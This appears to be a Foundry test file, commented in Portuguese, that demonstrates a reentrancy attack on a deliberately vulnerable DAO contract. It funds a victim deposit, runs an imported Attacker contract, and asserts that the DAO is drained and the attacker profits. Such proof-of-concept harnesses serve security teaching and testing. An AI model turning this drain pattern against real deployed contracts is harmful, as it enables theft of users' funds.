// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
// Imports apontando corretamente para a pasta src
import "src/Dao_atualizado.sol";
import "src/Attacker.sol";

contract DaoReentrancyTest is Test {
    VulnerableDAO dao;
    Attacker attacker;
    
    address user = address(0xBEEF); // Uma vítima inocente
    address hacker = address(0xBAD); // O atacante

    function setUp() public {
        // 1. Deploy da DAO
        dao = new VulnerableDAO();

        // 2. A vítima deposita 10 Ether na DAO (para ter o que roubar)
        vm.deal(user, 11 ether);
        vm.prank(user);
        dao.deposit{value: 10 ether}();

        // 3. Deploy do contrato do Atacante
        vm.prank(hacker);
        attacker = new Attacker(address(dao));
    }

    function testAttack() public {
        // Setup inicial
        vm.deal(hacker, 1 ether); // Hacker começa com apenas 1 ETH

        uint256 daoBalanceBefore = address(dao).balance;
        uint256 attackerBalanceBefore = address(attacker).balance;

        console.log("--- ANTES DO ATAQUE ---");
        console.log("Saldo da DAO:", daoBalanceBefore);
        console.log("Saldo do Hacker:", attackerBalanceBefore);

        // Verifica se a DAO tem os 10 ETH da vítima
        assertEq(daoBalanceBefore, 10 ether);

        // --- EXECUTANDO O ATAQUE ---
        vm.prank(hacker);
        attacker.attack{value: 1 ether}();
        // ---------------------------

        uint256 daoBalanceAfter = address(dao).balance;
        uint256 attackerBalanceAfter = address(attacker).balance;

        console.log("--- DEPOIS DO ATAQUE ---");
        console.log("Saldo da DAO:", daoBalanceAfter);
        console.log("Saldo do Hacker:", attackerBalanceAfter);

        // VERIFICAÇÕES (PROVA DO CRIME)
        // 1. A DAO deve ter sido drenada (ou ter muito menos que antes)
        assertLt(daoBalanceAfter, 1 ether); 
        
        // 2. O Atacante deve ter muito mais que o 1 ETH inicial
        assertGt(attackerBalanceAfter, 10 ether);
    }
}